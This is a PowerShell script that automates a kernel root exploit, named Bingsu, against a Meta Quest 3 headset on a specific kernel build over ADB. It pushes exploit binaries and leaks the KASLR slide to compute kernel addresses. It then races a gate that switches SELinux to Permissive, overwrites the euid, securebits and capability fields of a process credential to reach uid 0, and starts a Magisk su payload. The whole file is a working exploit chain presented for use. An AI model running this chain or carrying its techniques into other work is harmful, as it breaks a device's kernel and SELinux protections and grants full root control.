<#
.SYNOPSIS
  One-click Bingsu root for a Meta Quest 3 on the verified g3da build.

.DESCRIPTION
  Pushes the proven exploit and runtime payload from the local repositories,
  leaks the KASLR slide, wins the SELinux gate, starts the credential holder,
  runs the three-field fast chain (euid, securebits, cap_bset) and waits for
  the runtime-only Magisk payload to answer `su`.

  Every gate retries on-device. The default budget is 250 attempts per field.
  The display is put to sleep before the race: on build 53145330037100520 the
  SELinux gate won 0/50 attempts awake but 1/33 asleep. The script wakes the
  display again after the run unless it was already asleep.
  No partition is formatted, flashed, remounted or written.

.PARAMETER Serial
  ADB serial. Defaults to $env:ANDROID_SERIAL, then to adb's single device.

.PARAMETER Attempts
  Attempts per gate field. Default 250.

.PARAMETER KeepAwake
  Leave the display on. Race attempts are much slower and less reliable.

.PARAMETER PayloadDir
  Directory containing session.sh, singularity-Magisk.apk and the other
  runtime assets. Defaults to the sibling HorizonX repository.
#>
[CmdletBinding()]
param(
    [string]$Serial = $env:ANDROID_SERIAL,
    [ValidateRange(1, 1000)]
    [int]$Attempts = 250,
    [switch]$KeepAwake,
    [string]$PayloadDir
)

$ErrorActionPreference = 'Stop'
# A second ROOT.bat window must never start a second race: two gates fighting
# over the same sockets and status file is the one reliable way to get zero
# wins. The OS releases this handle if the process is closed or killed.
$lockPath = Join-Path $env:TEMP 'horizonx-bingsu-oneclick.lock'
try {
    $script:RunLock = [IO.File]::Open(
        $lockPath, [IO.FileMode]::OpenOrCreate, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None
    )
} catch {
    Write-Host 'Another ROOT.bat run is already active. Close it before retrying.' -ForegroundColor Yellow
    exit 1
}
$touched = $false
$sleptByUs = $false

$Repo = Split-Path -Parent $PSScriptRoot
$Tmp = '/data/local/tmp'
$DeviceBuild = [uint64]53145330034700520
$DeviceKernel = '5.10.252-g3da587732ff5'
$StaticCtype = [Convert]::ToUInt64('ffffffc009ee1d38', 16)
$StaticSelinux = [Convert]::ToUInt64('ffffffc00a9531d8', 16)
$StaticStub15 = [Convert]::ToUInt64('ffffffc0094400c0', 16)
$KernelBase = [Convert]::ToUInt64('ffffff8000000000', 16)
$MaxSlide = [Convert]::ToUInt64('100000000000', 16)

function Write-Step([string]$Text) {
    Write-Host ''
    Write-Host "== $Text ==" -ForegroundColor Cyan
}

function Find-Adb {
    $candidates = @(
        'C:\Android\adb.exe',
        (Join-Path $env:LOCALAPPDATA 'Android\Sdk\platform-tools\adb.exe')
    )
    foreach ($candidate in $candidates) {
        if (Test-Path -LiteralPath $candidate) { return $candidate }
    }
    $command = Get-Command adb.exe -ErrorAction SilentlyContinue
    if ($command) { return $command.Source }
    throw 'adb.exe was not found. Install Android platform-tools or set PATH.'
}

$Adb = Find-Adb

function Resolve-AdbSerial {
    if ($script:Serial) { return $script:Serial }
    $lines = & $Adb devices 2>$null | Select-Object -Skip 1 |
        Where-Object { $_ -match '\sdevice(\s|$)' }
    $serials = @($lines | ForEach-Object { ($_ -split '\s+')[0] })
    foreach ($candidate in $serials) {
        $codename = (& $Adb -s $candidate shell getprop ro.product.device 2>$null | Out-String).Trim()
        if ($codename -eq 'eureka') { return $candidate }
    }
    if ($serials.Count -eq 1) { return $serials[0] }
    if ($serials.Count -eq 0) {
        throw 'No ADB device is online. Connect USB, enable Wireless debugging, then retry.'
    }
    throw ("Multiple ADB devices are online. Pass -Serial <serial>; the Quest 3 is the " +
        "'eureka' device. Found: " + ($serials -join ', '))
}

$Serial = Resolve-AdbSerial

function Invoke-Adb {
    param(
        [Parameter(Mandatory)][string[]]$Arguments,
        [switch]$AllowFailure
    )
    $full = @()
    if ($Serial) { $full += @('-s', $Serial) }
    $full += $Arguments
    $previous = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    try {
        $output = & $Adb @full 2>&1
        $code = $LASTEXITCODE
    } finally {
        $ErrorActionPreference = $previous
    }
    $text = ($output | ForEach-Object { "$_" }) -join "`n"
    if ($code -ne 0 -and -not $AllowFailure) {
        throw "adb $($Arguments -join ' ') failed (rc=$code): $text"
    }
    return $text
}

function Sh([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command)).Trim()
}

function ShSoft([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command) -AllowFailure).Trim()
}

function Push-File([string]$Local, [string]$Remote) {
    if (-not (Test-Path -LiteralPath $Local)) {
        throw "Missing local payload: $Local"
    }
    Write-Host ("  push {0} ({1:N0} bytes)" -f (Split-Path -Leaf $Local), (Get-Item -LiteralPath $Local).Length)
    Invoke-Adb -Arguments @('push', $Local, $Remote) | Out-Null
}

function Hex([uint64]$Value) {
    return ('0x{0:x}' -f $Value)
}

function Get-Wakefulness {
    $text = ShSoft 'dumpsys power | grep -m1 mWakefulness='
    if ($text -match 'mWakefulness=([A-Za-z]+)') { return $Matches[1] }
    return ''
}

function Sleep-Headset {
    $state = Get-Wakefulness
    if ($state -eq 'Asleep') {
        Write-Host '  The display is already asleep.'
        return $false
    }
    Write-Step 'Putting the display to sleep for the race'
    ShSoft 'input keyevent 223' | Out-Null
    for ($i = 0; $i -lt 10; $i++) {
        Start-Sleep -Seconds 1
        if ((Get-Wakefulness) -eq 'Asleep') { break }
    }
    if ((Get-Wakefulness) -ne 'Asleep') {
        # KEYCODE_POWER toggles; only reach here when 223 left it awake.
        ShSoft 'input keyevent 26' | Out-Null
        Start-Sleep -Seconds 2
    }
    if ((Get-Wakefulness) -eq 'Asleep') {
        Write-Host '  Display off. The race is much more reliable asleep.' -ForegroundColor Green
        return $true
    }
    Write-Host '  WARNING: could not confirm sleep; continuing awake (much slower).' -ForegroundColor Yellow
    return $false
}

function Wake-Headset {
    if ((Get-Wakefulness) -eq 'Awake') { return }
    ShSoft 'input keyevent 224' | Out-Null
    Start-Sleep -Seconds 1
    if ((Get-Wakefulness) -ne 'Awake') {
        ShSoft 'input keyevent 26' | Out-Null
    }
}

try {
    Write-Step 'Checking the headset'
    $state = Invoke-Adb -Arguments @('get-state')
    if ($state -notmatch 'device') {
        throw "No ADB device. Connect USB, enable Wireless debugging, then retry. adb says: $state"
    }
    $bootId = Sh 'cat /proc/sys/kernel/random/boot_id'
    if (-not $bootId) { throw 'Could not read the boot id through ADB.' }

    $device = Sh 'getprop ro.product.device'
    if ($device -ne 'eureka') {
        throw "Bingsu is Quest 3 (eureka) only; this headset reports '$device'. Use Lantern for other devices."
    }
    $kernel = Sh 'uname -r'
    if ($kernel -ne $DeviceKernel) {
        throw "Bingsu is calibrated for $DeviceKernel only; this headset runs '$kernel'. Refusing to guess addresses."
    }
    $build = Sh 'getprop ro.build.version.incremental'
    $buildNumber = [uint64]0
    if (-not [uint64]::TryParse($build, [ref]$buildNumber)) {
        throw "Could not read ro.build.version.incremental (got '$build')."
    }
    if ($buildNumber -lt $DeviceBuild) {
        throw "Bingsu requires build $DeviceBuild or newer; this headset is on $build. " +
            'Use Lantern on older builds; Bingsu can be unstable there.'
    }
    Write-Host "  Quest 3 - kernel $kernel - build $build - boot $bootId"

    $shellIdentity = Sh 'id'
    $suId = ShSoft 'timeout 10 su -c id 2>/dev/null'
    if ($shellIdentity -match 'uid=0' -or $suId -match 'uid=0') {
        Write-Host ''
        Write-Host 'Root is already active on this boot. Nothing to do.' -ForegroundColor Green
        Write-Host ($suId -split "`n" | Select-Object -First 1)
        exit 0
    }

    # A gate left behind by a closed window keeps racing and starves the new
    # run. Stop gates and their one-shot exploit children, but never touch a
    # live holder: a holder with a partially written cred must be rebooted.
    $staleGate = ShSoft 'ps -A | grep bingsu_gate.sh'
    if ($staleGate) {
        Write-Host '  stopping an earlier Bingsu gate left by a closed window'
        ShSoft 'pkill -f bingsu_gate.sh; pkill -x uar_exp_er; pkill -x timeout' | Out-Null
        Start-Sleep -Seconds 1
    }
    $liveHolder = ShSoft 'ps -A | grep bingsu_hold_fast'
    if ($liveHolder) {
        throw 'A Bingsu holder from an earlier run is still alive. Reboot before retrying so a credential field is never subtracted twice.'
    }

    if (-not $PayloadDir) {
        $PayloadDir = Join-Path $Repo '..\HorizonX-Quest-Root\app\src\main\assets\payload'
    }
    $PayloadDir = [IO.Path]::GetFullPath($PayloadDir)
    if (-not (Test-Path -LiteralPath $PayloadDir)) {
        throw "Runtime payload directory not found: $PayloadDir. Pass -PayloadDir explicitly."
    }

    Write-Step 'Pushing the local Bingsu assets'
    $assets = [ordered]@{
        'uar_exp_er'           = Join-Path $Repo 'uar_exp_er'
        'bingsu_hold_fast'     = Join-Path $Repo 'bingsu_hold_fast'
        'filterprobe2'         = Join-Path $Repo 'filterprobe2'
        'bingsu_gate.sh'       = Join-Path $PSScriptRoot 'bingsu_gate.sh'
        'bingsu_chain.sh'      = Join-Path $PSScriptRoot 'bingsu_chain.sh'
        'bingsu_payload.sh'    = Join-Path $PSScriptRoot 'bingsu_payload.sh'
        'session.sh'           = Join-Path $PayloadDir 'session.sh'
        'singularity_magisk.sh'= Join-Path $PayloadDir 'singularity_magisk.sh'
        'singularity-Magisk.apk' = Join-Path $PayloadDir 'singularity-Magisk.apk'
        'asuid'                = Join-Path $PayloadDir 'asuid'
        'fixdir'               = Join-Path $PayloadDir 'fixdir'
        'submount'             = Join-Path $PayloadDir 'submount'
        'rb_daemon'            = Join-Path $PayloadDir 'rb_daemon'
        'rb_su'                = Join-Path $PayloadDir 'rb_su'
        'guard.sh'             = Join-Path $PayloadDir 'guard.sh'
        'librootbeer_su.so'    = Join-Path $PayloadDir 'librootbeer_su.so'
    }
    foreach ($name in $assets.Keys) {
        Push-File -Local $assets[$name] -Remote "$Tmp/$name"
    }
    Sh ("chmod 0777 $Tmp 2>/dev/null; mkdir -p $Tmp/rb 2>/dev/null; chmod 0777 $Tmp/rb 2>/dev/null; " +
        "chmod 755 $Tmp/uar_exp_er $Tmp/bingsu_hold_fast " +
        "$Tmp/bingsu_gate.sh $Tmp/bingsu_chain.sh $Tmp/bingsu_payload.sh " +
        "$Tmp/filterprobe2 $Tmp/session.sh $Tmp/singularity_magisk.sh " +
        "$Tmp/asuid $Tmp/fixdir $Tmp/submount $Tmp/rb_daemon $Tmp/rb_su $Tmp/guard.sh; " +
        "chmod 644 $Tmp/librootbeer_su.so $Tmp/singularity-Magisk.apk; " +
        ": > $Tmp/session.log; chmod 0666 $Tmp/session.log") | Out-Null

    Write-Step 'Leaking the KASLR slide'
    Sh "cd $Tmp; ./filterprobe2 >$Tmp/bingsu_kaslr.log 2>&1" | Out-Null
    $leak = Sh "logcat -b kernel -d | grep x28"
    $leakMatches = [regex]::Matches($leak, 'x28:\s*([0-9a-fA-F]{12,16})')
    if ($leakMatches.Count -eq 0) {
        throw 'The filter WARN did not leak x28. Tracefs may be disabled; reboot, reconnect ADB and retry.'
    }
    $x28 = [Convert]::ToUInt64($leakMatches[0].Groups[1].Value, 16)
    if ($x28 -lt $StaticCtype) { throw "x28 is below the kernel base: $(Hex $x28)" }
    $slide = $x28 - $StaticCtype
    if (($slide -band 0x1FFFFF) -ne 0) {
        throw "The leak is not 2 MB aligned: $(Hex $slide). Reboot before retrying."
    }
    if ($slide -ge $MaxSlide) {
        throw "The leak is not a plausible slide: $(Hex $slide). Reboot before retrying."
    }
    $selinux = $StaticSelinux + $slide
    $dtor = $StaticStub15 + $slide
    Write-Host "  x28=$(Hex $x28) slide=$(Hex $slide)"
    Write-Host "  selinux=$(Hex $selinux) dtor=$(Hex $dtor)"

    if ($KeepAwake) {
        Write-Host '  -KeepAwake set: the race may need many more attempts.' -ForegroundColor Yellow
    } else {
        $sleptByUs = Sleep-Headset
    }

    $enforce = Sh 'getenforce'
    $touched = $true
    if ($enforce -ne 'Permissive') {
        Write-Step "Winning SELinux (up to $Attempts attempts)"
        Sh ("cd $Tmp; rm -f g_selinux.status g_selinux.log; " +
            "BINGSU_EARLY_RETRY=300 setsid ./bingsu_gate.sh " +
            "$(Hex $selinux) 1 $(Hex $dtor) 1 selinux $Attempts " +
            "g_selinux.status g_selinux.log 250000 20000 4096 620 150 0 80 0 0 " +
            ">/dev/null 2>&1 & echo started") | Out-Null
        $status = ''
        $deadline = (Get-Date).AddMinutes(20)
        while ((Get-Date) -lt $deadline) {
            Start-Sleep -Seconds 2
            $status = Sh "cat $Tmp/g_selinux.status 2>/dev/null"
            if ($status -match '^GATE_DONE ok') { break }
            if ($status -match '^GATE_DONE') { throw "SELinux gate failed: $status. Reboot and retry." }
            if ($status -match '^GATE_PROGRESS') { Write-Host "  $status" }
        }
        if ($status -notmatch '^GATE_DONE ok') { throw 'The SELinux gate did not finish in 20 minutes. Reboot and retry.' }
        if ((Sh 'getenforce') -ne 'Permissive') {
            throw 'The SELinux gate reported success but getenforce is not Permissive. Reboot and retry.'
        }
        Write-Host '  SELinux is Permissive.' -ForegroundColor Green
    } else {
        Write-Host '  SELinux is already Permissive on this boot.'
    }

    Write-Step 'Starting the credential holder'
    Sh ("cd $Tmp; rm -f bingsu_go bingsu_hold.log bingsu_securebits; " +
        "nohup ./bingsu_hold_fast 219 $Tmp/bingsu_go $Tmp/bingsu_payload.sh fast " +
        ">bingsu_hold.log 2>&1 </dev/null & echo started") | Out-Null
    $cred = [uint64]0
    $holderPid = 0
    $deadline = (Get-Date).AddSeconds(60)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 1
        $holderLog = Sh "cat $Tmp/bingsu_hold.log 2>/dev/null"
        if ($holderLog -match 'BINGSU_LEAK_FAIL') {
            throw "The holder could not leak a cred: $holderLog. Reboot and retry."
        }
        $credMatch = [regex]::Match($holderLog, 'BINGSU_CRED=(0x[0-9a-fA-F]+)\s+site=(0x[0-9a-fA-F]+)\s+pid=(\d+)')
        if ($credMatch.Success) {
            $cred = [Convert]::ToUInt64($credMatch.Groups[1].Value.Substring(2), 16)
            $holderPid = [int]$credMatch.Groups[3].Value
            break
        }
    }
    if ($cred -eq 0 -or $holderPid -eq 0) {
        throw 'The holder did not print BINGSU_CRED within 60 seconds. Reboot and retry.'
    }
    if ($cred -lt $KernelBase) { throw "The holder returned an implausible cred: $(Hex $cred)" }
    $euid = $cred + 0x14
    $securebits = $cred + 0x24
    $capBset = $cred + 0x40
    Write-Host "  holder pid=$holderPid cred=$(Hex $cred)"
    Write-Host "  euid=$(Hex $euid) securebits=$(Hex $securebits) cap_bset=$(Hex $capBset)"

    Write-Step "Running the three-field chain (up to $Attempts attempts per field)"
    Sh ("cd $Tmp; rm -f chain.status chain.out; setsid ./bingsu_chain.sh " +
        "$(Hex $euid) $(Hex $securebits) $(Hex $capBset) " +
        "$(Hex $dtor) $holderPid 30000 $Attempts >chain.out 2>&1 & echo started") | Out-Null
    $chain = ''
    $deadline = (Get-Date).AddMinutes(30)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 2
        $chain = Sh "cat $Tmp/chain.status 2>/dev/null"
        if ($chain -match 'CHAIN_ALL_OK') { break }
        if ($chain -match 'ABORT|GATE_DONE (fail|unexpected|oom|panic|timeout|unverified)') {
            throw "The chain stopped: $chain. Reboot before retrying so a field is never subtracted twice."
        }
        $last = ($chain -split "`n" | Where-Object { $_ } | Select-Object -Last 1)
        if ($last) { Write-Host "  $last" }
    }
    if ($chain -notmatch 'CHAIN_ALL_OK') {
        throw 'The three-field chain did not finish in 30 minutes. Reboot before retrying.'
    }
    Write-Host '  All three fields verified on-device; releasing through asuid 0.' -ForegroundColor Green

    Write-Step 'Waiting for the Magisk payload'
    $deadline = (Get-Date).AddMinutes(10)
    $released = $false
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 2
        $holderLog = Sh "cat $Tmp/bingsu_hold.log 2>/dev/null"
        $sessionLog = Sh "cat $Tmp/session.log 2>/dev/null"
        if ($holderLog -match 'BINGSU_ROOT_PARTIAL|BINGSU_FAST_PARTIAL') {
            throw "The holder refused to release a partial cred: $holderLog"
        }
        if ($holderLog -match 'BINGSU_TIMEOUT') { throw 'The holder timed out waiting for the marker.' }
        $payloadDone = [regex]::Match($holderLog, 'BINGSU_PAYLOAD_DONE rc=(\d+)')
        if ($payloadDone.Success) {
            if ($payloadDone.Groups[1].Value -ne '0') {
                throw "The Magisk payload returned rc=$($payloadDone.Groups[1].Value). Session tail: $sessionLog"
            }
            if ($sessionLog -match 'SESSION_DONE') { $released = $true; break }
        }
    }
    if (-not $released) { throw 'The Magisk session did not finish in 10 minutes.' }

    Write-Step 'Verifying real root'
    $finalBoot = Sh 'cat /proc/sys/kernel/random/boot_id'
    if ($finalBoot -ne $bootId) { throw 'The headset rebooted during the run. Start again on the new boot.' }
    $suId = ShSoft 'timeout 15 su -c id 2>/dev/null'
    $magisk = ShSoft 'pidof magiskd'
    $enforce = Sh 'getenforce'
    Write-Host $suId
    Write-Host "  magiskd=$magisk selinux=$enforce boot=$finalBoot"
    if ($suId -notmatch 'uid=0') { throw "su did not answer as uid 0: $suId" }
    if (-not $magisk) { throw 'su answered as uid 0 but magiskd is not running.' }
    if ($sleptByUs) {
        Wake-Headset
        Write-Host '  Display woken.'
    }
    Write-Host ''
    Write-Host 'SUCCESS: real uid=0 on the running boot. No partition was written.' -ForegroundColor Green
    exit 0
} catch {
    if ($sleptByUs) { Wake-Headset }
    Write-Host ''
    Write-Host "FAILED: $($_.Exception.Message)" -ForegroundColor Red
    if ($touched) {
        Write-Host 'Reboot the headset before retrying so a partially written field is never subtracted twice.' -ForegroundColor Yellow
    } else {
        Write-Host 'Nothing was changed on the device.' -ForegroundColor Yellow
    }
    exit 1
}



